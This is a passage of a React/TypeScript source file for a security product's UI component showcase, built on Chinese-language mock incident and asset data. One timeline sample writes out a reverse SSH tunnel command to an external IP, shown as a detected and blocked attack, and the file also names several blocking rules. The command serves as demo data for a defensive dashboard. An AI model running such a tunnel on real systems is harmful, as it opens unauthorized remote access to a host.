import React, { useMemo, useState } from 'react';
import {
  Activity,
  ArrowRight,
  Bell,
  Check,
  ChevronDown,
  ChevronRight,
  Clock,
  Copy,
  Cpu,
  Download,
  Eye,
  Ghost,
  GitBranch,
  GitCompareArrows,
  History,
  LayoutGrid,
  LayoutList,
  List,
  MoreHorizontal,
  Network,
  PanelTop,
  Play,
  Plus,
  Radar,
  RefreshCw,
  Search,
  Server,
  ShieldAlert,
  ShieldBan,
  ShieldCheck,
  SlidersHorizontal,
  Sparkles,
  StopCircle,
  Terminal,
  Trash2,
  X,
  Zap,
} from 'lucide-react';
import { PageHeader, SeverityText } from '../common/SecurityPrimitives';
import {
  AEGIS_BUTTON_SPEC,
  AEGIS_TOAST_SUITES,
  AegisButton,
  AegisButtonGroup,
  AegisCheckbox,
  AegisCheckboxGroup,
  AegisDrawer,
  AegisDrawerSize,
  AegisEmptyState,
  AegisIconButton,
  AegisInput,
  AegisModal,
  AegisModalVariant,
  AegisPagination,
  AegisRadioGroup,
  AegisRowActions,
  AegisRowActionsVariant,
  AegisSelect,
  AegisSelectOption,
  AegisSemanticState,
  AegisSkeletonCards,
  AegisSkeletonRows,
  AegisSplitButton,
  AegisStatusControl,
  AegisSwitch,
  AEGIS_BASE_UNIT_PX,
  AEGIS_COMPONENT_RADIUS_MATRIX,
  AEGIS_DRAWER_SPEC,
  AEGIS_FONT_SIZE_SCALE,
  AEGIS_FORM_SPEC,
  AEGIS_GLASS_TABLE_SPEC,
  AEGIS_MODAL_SPEC,
  AEGIS_RADIUS_TOKENS,
  AEGIS_SPACING_SCALE,
  AegisTable,
  AegisTableColumn,
  AegisTableRowAction,
  AegisTableRowLines,
  AegisTableVariant,
  AegisTabs,
  AegisTextarea,
  AegisTimeline,
  AegisTimelineNode,
  AegisToastCard,
  AegisToastItem,
  AegisToastTone,
  AegisToastVariant,
  AegisToastViewport,
  AegisUpload,
  AegisUploadFileItem,
} from '../ui';
import { Severity } from '../../types/navigation';
import { LIST_FILTER_PICK, ListFilterSpec } from './showcase/ListFilterSpec';

type ShowcaseModalKey = AegisModalVariant | 'width-standard' | 'width-wide' | 'width-ultra';

const MODAL_ACTION_OPTIONS: AegisSelectOption[] = [
  { value: 'block-alert', label: '阻断出向并触发告警', hint: 'P0 实时拦截' },
  { value: 'audit-only', label: '仅记录 eBPF 审计日志', hint: '灰度观察模式' },
  { value: 'soar-isolate', label: '自动联动 SOAR 隔离', hint: '高危阈值触发' },
];

const PORT_DIFF_ROWS = [
  {
    port: '22/TCP',
    service: 'OpenSSH 9.6 管理通道',
    baseline: '仅内网跳板机',
    current: '仅内网跳板机',
    status: 'unchanged' as const,
    risk: '基线一致',
  },
  {
    port: '443/TCP',
    service: 'Envoy TLS Ingress',
    baseline: '0.0.0.0/0',
    current: '0.0.0.0/0',
    status: 'unchanged' as const,
    risk: '正常暴露',
  },
  {
    port: '2244/TCP',
    service: 'ssh -N -R 反向隧道',
    baseline: '未监听',
    current: '185.220.101.47',
    status: 'added-critical' as const,
    risk: '新增高危外连',
  },
  {
    port: '6379/TCP',
    service: 'Redis 未授权缓存实例',
    baseline: '127.0.0.1',
    current: '0.0.0.0/0',
    status: 'added-warn' as const,
    risk: '暴露面扩大',
  },
  {
    port: '8080/TCP',
    service: '旧版调试代理端口',
    baseline: '10.24.0.0/16',
    current: '已关闭',
    status: 'removed' as const,
    risk: '已收敛下线',
  },
];

const BATCH_RULE_ROWS = [
  {
    id: 'R-01',
    name: 'prod-ssh-outbound-block',
    proto: 'TCP/2244',
    action: '阻断 + SOAR',
    priority: 'P0',
  },
  {
    id: 'R-02',
    name: 'redis-public-bind-deny',
    proto: 'TCP/6379',
    action: '拦截公网监听',
    priority: 'P1',
  },
  {
    id: 'R-03',
    name: 'imds-ssrf-token-guard',
    proto: 'HTTP/169.254',
    action: '冻结子进程',
    priority: 'P0',
  },
  {
    id: 'R-04',
    name: 'kubelet-anon-auth-block',
    proto: 'TCP/10250',
    action: '仅内网白名单',
    priority: 'P1',
  },
];

type CategoryFilter =
  | 'all'
  | 'tokens'
  | 'page-header'
  | 'table'
  | 'pagination'
  | 'modal'
  | 'drawer'
  | 'tabs'
  | 'form'
  | 'button'
  | 'upload'
  | 'row-actions'
  | 'timeline'
  | 'state'
  | 'toast'
  | 'list-filter';

interface SampleAssetRow {
  id: string;
  host: string;
  ip: string;
  severity: Severity;
  ports: number;
  owner: string;
  status: '在线' | '隔离中';
}

const SAMPLE_ROWS: SampleAssetRow[] = [
  {
    id: 'AST-01',
    host: 'prod-api-gw-02',
    ip: '10.24.18.14',
    severity: 'critical',
    ports: 4,
    owner: '林致远',
    status: '在线',
  },
  {
    id: 'AST-02',
    host: 'k8s-worker-node-09',
    ip: '10.24.31.109',
    severity: 'high',
    ports: 7,
    owner: '陈思琪',
    status: '隔离中',
  },
  {
    id: 'AST-03',
    host: 'redis-cache-staging-03',
    ip: '10.24.92.11',
    severity: 'medium',
    ports: 2,
    owner: '周子昂',
    status: '在线',
  },
  {
    id: 'AST-04',
    host: 'auth-sso-core-01',
    ip: '10.24.04.22',
    severity: 'low',
    ports: 3,
    owner: '林致远',
    status: '在线',
  },
];

const SELECT_ASSET_OPTIONS: AegisSelectOption[] = [
  { value: 'prod-core', label: '生产核心集群 (prod-core)', hint: '42 台主机 · 高保障等级', group: '生产核心域' },
  { value: 'k8s-mesh', label: '容器微服务集群 (k8s-mesh)', hint: '68 个工作节点', group: '生产核心域' },
  { value: 'dmz-edge', label: '公网边界网关区 (dmz-edge)', hint: '12 个入口节点', group: '边界与办公域' },
  { value: 'fin-office', label: '财务办公网段 (fin-office)', hint: '19 台终端', group: '边界与办公域' },
  { value: 'staging-lab', label: '预发测试环境 (staging-lab)', hint: '24 台实例', group: '测试域' },
];

const SENSOR_OPTIONS: AegisSelectOption[] = [
  { value: 'edr', label: 'EDR 终端探针' },
  { value: 'ndr', label: 'NDR 旁路传感器' },
  { value: 'cloud', label: 'CloudSec 审计' },
  { value: 'honeypot', label: '勒索诱饵节点' },
];

const TIMELINE_EVENTS: AegisTimelineNode[] = [
  {
    id: 'tl-1',
    time: '22:04:19',
    title: 'NDR 捕获非标准端口反向 SSH 隧道',
    actor: 'ndr-core-01',
    detail: '检测到 prod-api-gw-02 向外部地址 185.220.101.47:2244 持续传输加密载荷 (148.4 MB)。',
    command: 'ssh -N -R 2244:127.0.0.1:22 ops-relay@185.220.101.47',
    tone: 'danger',
  },
  {
    id: 'tl-2',
    time: '22:04:26',
    title: 'EDR 触发微隔离阻断并冻结子进程树',
    actor: '自动剧本 SOAR-04',
    detail: '已挂起 PID 29410 进程并拦截新增出向 TCP 握手请求。',
    tone: 'violet',
  },
  {
    id: 'tl-3',
    time: '22:07:05',
    title: '安全分析师完成凭证轮换与节点复核',
    actor: '林致远',
    detail: '临时密钥已吊销，公网暴露端口收敛完毕，工单进入闭环归档。',
    tone: 'success',
  },
];

const STEPPER_NODES: AegisTimelineNode[] = [
  { id: 'st-1', time: '22:04:19', title: '告警发现', detail: 'NDR 与 EDR 双重命中' },
  { id: 'st-2', time: '22:04:26', title: '自动遏制', detail: '下发主机微隔离策略' },
  { id: 'st-3', time: '22:06:10', title: '深度溯源', detail: 'XQL 关联进程父子链' },
  { id: 'st-4', time: '待确认', title: '复盘闭环', detail: '归档并更新基线规则' },
];

const CATEGORY_OPTIONS: { id: CategoryFilter; label: string; count?: number }[] = [
  { id: 'all', label: '全部规范', count: 15 },
  { id: 'tokens', label: '间距·圆角·字号' },
  { id: 'page-header', label: '页面头部', count: 8 },
  { id: 'table', label: '表格', count: 5 },
  { id: 'list-filter', label: '列表过滤', count: 2 },
  { id: 'pagination', label: '分页', count: 6 },
  { id: 'modal', label: '弹框', count: 2 },
  { id: 'drawer', label: '抽屉', count: 1 },
  { id: 'tabs', label: 'Tab', count: 4 },
  { id: 'form', label: '表单', count: 7 },
  { id: 'button', label: '按钮', count: 8 },
  { id: 'upload', label: '上传', count: 5 },
  { id: 'row-actions', label: '行操作', count: 5 },
  { id: 'timeline', label: '时间线', count: 5 },
  { id: 'state', label: '空/控状态', count: 6 },
  { id: 'toast', label: 'Toast', count: 4 },
];

function SectionHeading({
  index,
  title,
  description,
  pickedLabel,
}: {
  index: string;
  title: string;
  description: string;
  pickedLabel?: string;
}) {
  return (
    <div className="flex flex-wrap items-end justify-between gap-3 pb-3 border-b border-slate-200/80 dark:border-slate-800/90">
      <div>
        <h2 className="text-lg font-semibold text-slate-900 dark:text-white font-display">
          {index}. {title}
        </h2>
        <p className="mt-0.5 text-[13px] text-slate-500 dark:text-slate-400">{description}</p>
      </div>
      {pickedLabel && (
        <span className="text-xs text-violet-700 dark:text-violet-300 font-medium">
          当前偏好：{pickedLabel}
        </span>
      )}
    </div>
  );
}

function VariantHeader({
  name,
  subtitle,
  selected,
  onPick,
}: {
  name: string;
  subtitle: string;
  selected: boolean;
  onPick: () => void;
}) {
  return (
    <div className="flex items-center justify-between gap-3 mb-3">
      <div>
        <h3 className="text-[15px] font-semibold text-slate-900 dark:text-slate-100">{name}</h3>
        <p className="text-[11px] text-slate-500 dark:text-slate-400">{subtitle}</p>
      </div>
      <button
        type="button"
        onClick={onPick}
        className={`inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg text-xs font-medium transition-colors whitespace-nowrap shrink-0 ${
          selected
            ? 'bg-violet-600 text-white shadow-xs'
            : 'border border-slate-200 dark:border-slate-700 text-slate-600 dark:text-slate-300 hover:bg-slate-100 dark:hover:bg-slate-800'
        }`}
      >
        {selected && <Check className="w-3 h-3" />}
        <span>{selected ? '已选偏好' : '选用此样式'}</span>
      </button>
    </div>
  );
}

export function ComponentShowcaseView() {
  const [category, setCategory] = useState<CategoryFilter>('all');

  const [picks, setPicks] = useState({
    pageHeader: '样式 B · 标准竖排双行 + 右侧垂直居中收敛',
    table: 'glass（悬浮磨砂）',
    pagination: 'capsule（极光胶囊）',
    modal: 'glass（磨砂居中）',
    drawer: 'floating（540px 悬浮圆角）',
    tabs: 'capsule（流光胶囊）',
    form: '标准微弧 + 可搜索/标签下拉 + 策略卡片组',
    button: 'aurora + glass（流光主次组合）',
    upload: 'queue（多文件队列）',
    rowActions: 'dropdown（收纳式菜单）',
    timeline: 'audit（纵轴溯源线）',
    state: 'glass-empty + semantic（磨砂空态与控状态）',
    toast: 'aurora-pill（极光宝石胶囊）',
    listFilter: LIST_FILTER_PICK,
  });
  const [copiedSummary, setCopiedSummary] = useState(false);

  // Page Header Showcase interactive preview state
  const [headerGroupFilter, setHeaderGroupFilter] = useState<'all' | 'declutter' | 'baseline'>('all');
  const [headerPreviewMoreA, setHeaderPreviewMoreA] = useState(false);
  const [headerPreviewMoreB, setHeaderPreviewMoreB] = useState(false);
  const [headerPreviewMoreD, setHeaderPreviewMoreD] = useState(false);
  const [headerPreviewMoreE, setHeaderPreviewMoreE] = useState(false);
  const [headerPreviewMoreF, setHeaderPreviewMoreF] = useState(false);
  const [headerPreviewMoreG, setHeaderPreviewMoreG] = useState(false);
  const [headerPreviewMoreH, setHeaderPreviewMoreH] = useState(false);
  const [headerPreviewFacetG, setHeaderPreviewFacetG] = useState<'all' | 'high' | 'zombie' | 'uninstalled'>('all');
  const [headerPreviewFacetH, setHeaderPreviewFacetH] = useState<'all' | 'high' | 'exposed' | 'zombie'>('all');
  const [headerPreviewRange, setHeaderPreviewRange] = useState<'today' | '24h' | '7d' | '30d'>('7d');
  const [headerPreviewTrafficTab, setHeaderPreviewTrafficTab] = useState<'graph' | 'raw'>('graph');
  const [headerPreviewTaskLayout, setHeaderPreviewTaskLayout] = useState<'table' | 'group'>('table');

  // 01. Table
  const [tableVariantPreview, setTableVariantPreview] = useState<AegisTableVariant>('glass');
  const [glassRowLines, setGlassRowLines] = useState<AegisTableRowLines>(2);
  const [tableActionMode, setTableActionMode] = useState<'button' | 'collapsed'>('button');
  const [selectedRows, setSelectedRows] = useState<string[]>(['AST-01']);
  const [sortKey, setSortKey] = useState<string>('ports');
  const [sortOrder, setSortOrder] = useState<'asc' | 'desc'>('desc');

  // 02. Pagination
  const [capsulePage, setCapsulePage] = useState(3);
  const [capsuleBarPage, setCapsuleBarPage] = useState(3);
  const [capsuleBarPageSize, setCapsuleBarPageSize] = useState(20);
  const [minimalPage, setMinimalPage] = useState(2);
  const [compactPage, setCompactPage] = useState(4);
  const [compactPageSize, setCompactPageSize] = useState(20);
  const [stepperPage, setStepperPage] = useState(2);
  const [loadedCount, setLoadedCount] = useState(60);
  const [loadingMore, setLoadingMore] = useState(false);

  // 03-04. Modal & Drawer
  const [activeModal, setActiveModal] = useState<ShowcaseModalKey | null>(null);
  const [activeDrawer, setActiveDrawer] = useState<AegisDrawerSize | null>(null);
  const [modalRuleName, setModalRuleName] = useState('prod-ssh-outbound-block');
  const [modalActionMode, setModalActionMode] = useState('block-alert');
  const [modalImmediateEnable, setModalImmediateEnable] = useState(true);
  const [dangerConfirmHost, setDangerConfirmHost] = useState('');
  const [batchPolicyName, setBatchPolicyName] = useState('prod-zero-trust-baseline-v3');
  const [batchRateLimit, setBatchRateLimit] = useState('50 Mbps / 节点');
  const [batchCanaryEnable, setBatchCanaryEnable] = useState(true);

  const openModal = (key: ShowcaseModalKey) => {
    setActiveDrawer(null);
    if (key === 'danger') {
      setDangerConfirmHost('');
    }
    setActiveModal(key);
  };

  const openDrawer = (size: AegisDrawerSize) => {
    setActiveModal(null);
    setActiveDrawer(size);
  };

  // 05. Tabs
  const [tabCapsule, setTabCapsule] = useState('overview');
  const [tabSegmented, setTabSegmented] = useState('all');
  const [tabUnderline, setTabUnderline] = useState('timeline');
  const [tabPill, setTabPill] = useState('critical');

  // 06. Form (7 control groups)
  const [inputStd, setInputStd] = useState('prod-api-gw-02');
  const [inputIpError, setInputIpError] = useState('10.24.999.1');
  const [inputSecret, setInputSecret] = useState('aegis_tok_9842c1a7f0e2');
  const [selectStd, setSelectStd] = useState('prod-core');
  const [selectSearch, setSelectSearch] = useState('dmz-edge');
  const [selectGrouped, setSelectGrouped] = useState('k8s-mesh');
  const [selectSingleError, setSelectSingleError] = useState('');
  const [selectMulti, setSelectMulti] = useState<string[]>(['edr', 'ndr']);
  const [selectTagMulti, setSelectTagMulti] = useState<string[]>(['edr', 'ndr', 'cloud']);
  const [selectMultiError, setSelectMultiError] = useState<string[]>([]);
  const [inputRemark, setInputRemark] = useState('仅允许运维跳板机 10.24.0.10 访问管理端口');
  const [inputRemarkError, setInputRemarkError] = useState('待补充');
  const [checkAutoIsolate, setCheckAutoIsolate] = useState(true);
  const [checkAuditLog, setCheckAuditLog] = useState(true);
  const [checkConfirmError, setCheckConfirmError] = useState(false);
  const [radioMode, setRadioMode] = useState<'block' | 'alert' | 'monitor'>('block');
  const [radioErrorPick, setRadioErrorPick] = useState<string>('');
  const [radioCardPlan, setRadioCardPlan] = useState<'strict' | 'balanced' | 'audit'>('balanced');
  const [checkGroupList, setCheckGroupList] = useState<string[]>([]);
  const [cardMultiValues, setCardMultiValues] = useState<string[]>(['ebpf', 'tls']);
  const [switchRealtime, setSwitchRealtime] = useState(true);
  const [switchCanary, setSwitchCanary] = useState(false);
  const [switchLabeled, setSwitchLabeled] = useState(true);

  // 07. Button
  const [btnLoading, setBtnLoading] = useState(false);
  const [btnRange, setBtnRange] = useState('list');

  // 10. Upload
  const [uploadFiles, setUploadFiles] = useState<AegisUploadFileItem[]>([
    { id: 'u1', name: 'edr-ransomware-yara-v4.yar', size: '128 KB', progress: 100, status: 'done' },
    { id: 'u2', name: 'prod-tls-root-ca.pem', size: '4.2 KB', progress: 68, status: 'uploading' },
    {
      id: 'u3',
      name: 'legacy-ioc-feed.csv',
      size: '1.8 MB',
      progress: 0,
      status: 'error',
      errorText: '第 142 行 SHA256 摘要长度异常',
    },
  ]);

  // 11. Row Actions
  const [rowActionStyle, setRowActionStyle] = useState<AegisRowActionsVariant>('inline-text');

  // 12. Timeline
  const [stepperIdx, setStepperIdx] = useState(2);

  // 13. State View
  const [skeletonMode, setSkeletonMode] = useState<'none' | 'rows' | 'cards'>('none');

  // 14. Toasts
  const [toasts, setToasts] = useState<AegisToastItem[]>([]);

  const pushToast = (
    variant: AegisToastVariant,
    tone: AegisToastTone,
    title: string,
    description?: string,
    duration = 3800
  ) => {
    const id = `${Date.now()}-${Math.random().toString(36).slice(2, 6)}`;
    setToasts((prev) => [
      ...prev.slice(-4),
      {
        id,
        variant,
        tone,
        title,
        description,
        duration,
      },
    ]);
  };

  const triggerToastBurst = (variant: AegisToastVariant) => {
    const withDesc = variant === 'aurora-pill-detail' || variant === 'aurora-glass';
    const samples: { tone: AegisToastTone; title: string; description?: string }[] = [
      {
        tone: 'success',
        title: '微隔离策略下发成功',
        description: withDesc ? '42 台核心主机已完成规则热加载。' : undefined,
      },
      {
        tone: 'error',
        title: '远程传感器心跳同步失败',
        description: withDesc ? '节点 ndr-edge-07 响应超时，请检查连通性。' : undefined,
      },
      {
        tone: 'warning',
        title: '检测到高危端口异常暴露',
        description: withDesc ? 'prod-api-gw-02 新增 2244/TCP 外连监听。' : undefined,
      },
      {
        tone: 'info',
        title: '全量脆弱性指纹库已更新',
        description: withDesc ? '新增 18 条 CVE 检测规则并同步至边缘探针。' : undefined,
      },
    ];
    samples.forEach((sample, idx) => {
      setTimeout(() => {
        pushToast(variant, sample.tone, sample.title, sample.description);
      }, idx * 140);
    });
  };

  const handleAddFiles = (fileList: FileList | null) => {
    if (!fileList || fileList.length === 0) return;
    const added: AegisUploadFileItem[] = Array.from(fileList).map((file, idx) => ({
      id: `f-${Date.now()}-${idx}`,
      name: file.name,
      size:
        file.size >= 1024 * 1024
          ? `${(file.size / (1024 * 1024)).toFixed(1)} MB`
          : `${Math.max(1, Math.round(file.size / 1024))} KB`,
      progress: 100,
      status: 'done',
    }));
    setUploadFiles((prev) => [...added, ...prev]);
    pushToast('capsule', 'success', `已添加 ${added.length} 个文件至队列`);
  };

  const sortedRows = useMemo(() => {
    const copy = [...SAMPLE_ROWS];
    if (sortKey === 'ports') {
      copy.sort((a, b) => (sortOrder === 'asc' ? a.ports - b.ports : b.ports - a.ports));
    } else if (sortKey === 'host') {
      copy.sort((a, b) =>
        sortOrder === 'asc' ? a.host.localeCompare(b.host) : b.host.localeCompare(a.host)
      );
    }
    return copy;
  }, [sortKey, sortOrder]);

  const tableColumns: AegisTableColumn<SampleAssetRow>[] = [
    {
      key: 'id',
      header: '资产 ID',
      width: 'minmax(84px, 0.72fr)',
      render: (r) => (
        <span className="font-mono text-xs text-slate-500 dark:text-slate-400">{r.id}</span>
      ),
    },
    {
      key: 'host',
      header: '主机节点',
      sortable: true,
      width: 'minmax(196px, 1.85fr)',
      render: (r) =>
        tableVariantPreview === 'glass' && glassRowLines === 1 ? (
          <div className="flex items-center gap-2 min-w-0">
            <span className="font-mono text-[13px] font-medium text-slate-900 dark:text-slate-100 truncate">
              {r.host}
            </span>
            <span className="font-mono text-[11px] text-slate-400 dark:text-slate-500 shrink-0">
              {r.ip}
            </span>
          </div>
        ) : (
          <div className="leading-tight">
            <p className="font-mono text-[13px] font-medium text-slate-900 dark:text-slate-100 leading-[18px]">
              {r.host}
            </p>
            <p className="font-mono text-[11px] text-slate-400 dark:text-slate-500 leading-[16px]">
              {r.ip}
            </p>
          </div>
        ),
    },
    {
      key: 'severity',
      header: '风险等级',
      width: 'minmax(92px, 0.85fr)',
      render: (r) => <SeverityText severity={r.severity} />,
    },
    {
      key: 'ports',
      header: '开放端口',
      align: 'right',
      sortable: true,
      width: 'minmax(90px, 0.78fr)',
      render: (r) => <span className="font-mono font-medium">{r.ports}</span>,
    },
    {
      key: 'owner',
      header: '负责人',
      width: 'minmax(88px, 0.82fr)',
      render: (r) => <span>{r.owner}</span>,
    },
    {
      key: 'status',
      header: '运行状态',
      align: 'right',
      width: 'minmax(86px, 0.78fr)',
      render: (r) => (
        <span
          className={`text-xs font-medium ${
            r.status === '隔离中'
              ? 'text-amber-600 dark:text-amber-400'
              : 'text-emerald-600 dark:text-emerald-400'
          }`}
        >
          {r.status}
        </span>
      ),
    },
  ];

  const tableRowActions = (row: SampleAssetRow): AegisTableRowAction<SampleAssetRow>[] => {
    const baseActions: AegisTableRowAction<SampleAssetRow>[] = [
      {
        id: 'inspect',
        label: '研判',
        tone: 'primary',
        onClick: () => openDrawer('md'),
      },
      {
        id: 'isolate',
        label: row.status === '隔离中' ? '解封' : '隔离',
        tone: 'default',
        onClick: () => openModal('danger'),
      },
      {
        id: 'ignore',
        label: '忽略',
        tone: 'danger',
        onClick: () => pushToast('aurora-pill', 'warning', `已将 ${row.host} 标记为忽略`),
      },
    ];

    if (tableActionMode === 'collapsed') {
      return [
        {
          id: 'inspect',
          label: '进入研判抽屉',
          tone: 'primary',
          icon: <Eye className="w-3.5 h-3.5" />,
          onClick: () => openDrawer('md'),
        },
        {
          id: 'hunt',
          label: '发起 XQL 溯源',
          tone: 'default',
          icon: <Terminal className="w-3.5 h-3.5" />,
          onClick: () => pushToast('capsule', 'info', `已加载 ${row.host} 的 XQL 溯源条件`),
        },
        {
          id: 'isolate',
          label: row.status === '隔离中' ? '解除网络隔离' : '执行主机隔离',
          tone: 'default',
          icon: <ShieldBan className="w-3.5 h-3.5" />,
          onClick: () => openModal('danger'),
        },
        {
          id: 'ignore',
          label: '标记为忽略',
          tone: 'danger',
          icon: <Trash2 className="w-3.5 h-3.5" />,
          onClick: () => pushToast('aurora-pill', 'warning', `已将 ${row.host} 标记为忽略`),
        },
      ];
    }

    return baseActions;
  };

  const rowActionColumns: AegisTableColumn<SampleAssetRow>[] = [
    {
      key: 'host',
      header: '主机节点',
      render: (r) => (
        <span className="font-mono text-[13px] font-medium text-slate-900 dark:text-slate-100">
          {r.host} ({r.ip})
        </span>
      ),
    },
    {
      key: 'severity',
      header: '风险等级',
      render: (r) => <SeverityText severity={r.severity} />,
    },
    {
      key: 'actions',
      header: '行操作列',
      align: 'right',
      render: (r) => (
        <AegisRowActions
          variant={rowActionStyle}
          onInspect={() => openDrawer('md')}
          onHunt={() => pushToast('capsule', 'info', `已加载 ${r.host} 的 XQL 溯源条件`)}
          onIsolate={() => openModal('danger')}
          onDelete={() =>
            pushToast('aurora-pill', 'warning', `已将 ${r.host} 标记为忽略`)
          }
        />
      ),
    },
  ];

  const handleSort = (key: string) => {
    if (sortKey === key) {
      setSortOrder((prev) => (prev === 'asc' ? 'desc' : 'asc'));
    } else {
      setSortKey(key);
      setSortOrder('desc');
    }
  };

  const handleCopySummary = () => {
    const summary = [
      `页面头部: ${picks.pageHeader}`,
      `表格: ${picks.table}`,
      `分页: ${picks.pagination}`,
      `弹框: ${picks.modal}`,
      `抽屉: ${picks.drawer}`,
      `Tab: ${picks.tabs}`,
      `表单: ${picks.form}`,
      `按钮: ${picks.button}`,
      `上传: ${picks.upload}`,
      `表格行操作: ${picks.rowActions}`,
      `时间线: ${picks.timeline}`,
      `空/控状态: ${picks.state}`,
      `Toast: ${picks.toast}`,
      `列表过滤: ${picks.listFilter}`,
    ].join('\n');
    navigator.clipboard?.writeText(summary).catch(() => {});
    setCopiedSummary(true);
    pushToast('capsule', 'success', '已复制全部 14 项选型偏好');
    setTimeout(() => setCopiedSummary(false), 1800);
  };

  const showSection = (id: CategoryFilter) => category === 'all' || category === id;

  return (
    <div className="space-y-9">
      <PageHeader
        title="AegisXDR 组件样式规范库"
        subtitle="12 类组件体系 · 精雕浅色磨砂玻璃与暗夜炭黑（#060911）/ 蓝灰主体（#111827）光影层次"
        actions={
          <AegisButton
            variant="aurora"
            leftIcon={copiedSummary ? <Check className="w-3.5 h-3.5" /> : <Copy className="w-3.5 h-3.5" />}
            onClick={handleCopySummary}
          >
            {copiedSummary ? '已复制选型清单' : '复制 14 项选型偏好'}
          </AegisButton>
        }
      />

      {/* Category Filter Bar */}
      <AegisTabs
        variant="pill-outline"
        value={category}
        onChange={setCategory}
        items={CATEGORY_OPTIONS}
      />

      {/* 00. BASE SPACING, BORDER RADIUS & FONT SIZE TOKENS */}
      {showSection('tokens') && (
        <section className="space-y-5">
          <SectionHeading
            index="00"
            title="基准间距、圆角与字号规范（Design Tokens）"
            description={`全局基于 ${AEGIS_BASE_UNIT_PX}px 基准栅格、6 级标准化圆角及 9 级 --fs-* 字号阶梯，同心嵌套遵循 R_inner = max(R_outer - Padding, 4px)`}
            pickedLabel="4px 栅格 · 6 级圆角 · 9 级字号"
          />

          <div className="grid grid-cols-1 lg:grid-cols-12 gap-5">
            {/* 6 级圆角视觉标尺 */}
            <div className="lg:col-span-7 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-4">
              <div className="flex flex-wrap items-baseline justify-between gap-2">
                <h3 className="text-base font-semibold text-slate-900 dark:text-white font-display">
                  6 级标准化圆角体系（禁止出现 10 / 14 / 18 / 24px 等非标值）
                </h3>
                <span className="font-mono text-[11px] text-slate-400 dark:text-slate-500">
                  DESIGN_SPEC.md
                </span>
              </div>

              <div className="divide-y divide-slate-200/65 dark:divide-white/[0.06]">
                {AEGIS_RADIUS_TOKENS.map((token) => {
                  const previewRadiusClass =
                    token.id === 'micro'
                      ? 'rounded-md'
                      : token.id === 'control-sm'
                      ? 'rounded-lg'
                      : token.id === 'control-md'
                      ? 'rounded-xl'
                      : token.id === 'surface'
                      ? 'rounded-2xl'
                      : token.id === 'shell'
                      ? 'rounded-[22px]'
                      : 'rounded-full';

                  return (
                    <div
                      key={token.id}
                      className="py-3 first:pt-1 last:pb-0 flex items-start gap-4"
                    >
                      <div
                        aria-hidden="true"
                        className={`w-11 h-11 shrink-0 bg-gradient-to-br from-violet-500/18 to-purple-500/8 border border-violet-500/45 dark:border-violet-400/45 flex items-center justify-center font-mono text-[11px] font-semibold text-violet-700 dark:text-violet-300 tabular-nums ${previewRadiusClass}`}
                      >
                        {token.id === 'pill' ? '∞' : token.pxLabel.replace('px', '')}
                      </div>
                      <div className="min-w-0 flex-1">
                        <div className="flex flex-wrap items-center gap-2 text-xs">
                          <span className="font-semibold text-slate-900 dark:text-slate-100">
                            {token.name}
                          </span>
                          <span aria-hidden="true" className="text-slate-300 dark:text-slate-600">
                            ·
                          </span>
                          <span className="font-mono text-[11px] text-violet-700 dark:text-violet-300 tabular-nums">
                            {token.pxLabel}
                          </span>
                          <span aria-hidden="true" className="text-slate-300 dark:text-slate-600">
                            ·
                          </span>
                          <code className="font-mono text-[11px] text-slate-500 dark:text-slate-400">
                            {token.tailwind}
                          </code>
                        </div>
                        <p className="mt-1 text-[11px] text-slate-500 dark:text-slate-400 leading-relaxed">
                          {token.usage}
                        </p>
                      </div>
                    </div>
                  );
                })}
              </div>
            </div>

            {/* 4px 基准间距阶梯 + 同心嵌套法则 */}
            <div className="lg:col-span-5 rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 flex flex-col justify-between gap-5">
              <div className="space-y-4">
                <div className="flex flex-wrap items-baseline justify-between gap-2">
                  <h3 className="text-base font-semibold text-slate-900 dark:text-white font-display">
                    4px 基准间距阶梯
                  </h3>
                  <span className="font-mono text-[11px] text-slate-400 dark:text-slate-500">
                    Base = 4px
                  </span>
                </div>

                <div className="space-y-3">
                  {AEGIS_SPACING_SCALE.map((step) => (
                    <div key={step.id} className="space-y-1">
                      <div className="flex items-center justify-between gap-2 text-xs">
                        <div className="flex items-center gap-2 min-w-0">
                          <span className="font-mono font-semibold text-slate-900 dark:text-slate-100 tabular-nums w-9 shrink-0">
                            {step.px}px
                          </span>
                          <span className="font-medium text-slate-700 dark:text-slate-200 truncate">
                            {step.role}
                          </span>
                        </div>
                        <code className="font-mono text-[11px] text-violet-700 dark:text-violet-300 shrink-0">
                          {step.tailwind}
                        </code>
                      </div>
                      <div className="flex items-center gap-3">
                        <div className="w-24 h-1.5 rounded-full bg-slate-200/75 dark:bg-white/[0.08] overflow-hidden shrink-0">
                          <div
                            className="h-full rounded-full bg-gradient-to-r from-violet-500 to-purple-600"
                            style={{ width: `${Math.min(100, Math.round((step.px / 36) * 100))}%` }}
                          />
                        </div>
                        <p className="text-[11px] text-slate-500 dark:text-slate-400 truncate">
                          {step.scenarios}
                        </p>
                      </div>
                    </div>
                  ))}
                </div>
              </div>

              <div className="pt-4 border-t border-slate-200/75 dark:border-white/[0.07] space-y-2 text-[11px] text-slate-500 dark:text-slate-400 leading-relaxed">
                <p className="font-semibold text-slate-800 dark:text-slate-200">
                  同心圆角与黄金比例法则
                </p>
                <p>
                  1. 同心嵌套：<code className="font-mono text-violet-700 dark:text-violet-300">R_inner = max(R_outer - Padding, 4px)</code>（如 16px 菜单内距 6px → 12px 选项）。
                </p>
                <p>
                  2. 按钮比例：水平内边距约为垂直内边距的 2 倍（如 <code className="font-mono">px-4 py-2</code>）；容器外边距 ≥ 子项间距。
                </p>
              </div>
            </div>
          </div>

          {/* 全组件圆角与间距对照矩阵 */}
          <div className="rounded-2xl bg-white/82 dark:bg-slate-900/75 backdrop-blur-xl border border-slate-200/85 dark:border-white/[0.09] overflow-hidden">
            <div className="px-5 py-4 border-b border-slate-200/75 dark:border-white/[0.07] flex flex-wrap items-center justify-between gap-2">
              <h3 className="text-base font-semibold text-slate-900 dark:text-white font-display">
                全组件基准圆角与间距对照表
              </h3>
              <span className="text-[11px] text-slate-500 dark:text-slate-400">
                覆盖分页、表格、输入框、下拉框、弹框、抽屉、按钮、Tab 及反馈组件
              </span>
            </div>
            <div className="overflow-x-auto workspace-scroll">
              <table className="w-full text-left border-collapse">
                <thead>
                  <tr className="border-b border-slate-200/80 dark:border-white/[0.07] bg-slate-100/55 dark:bg-white/[0.03] text-xs font-medium text-slate-500 dark:text-slate-400">
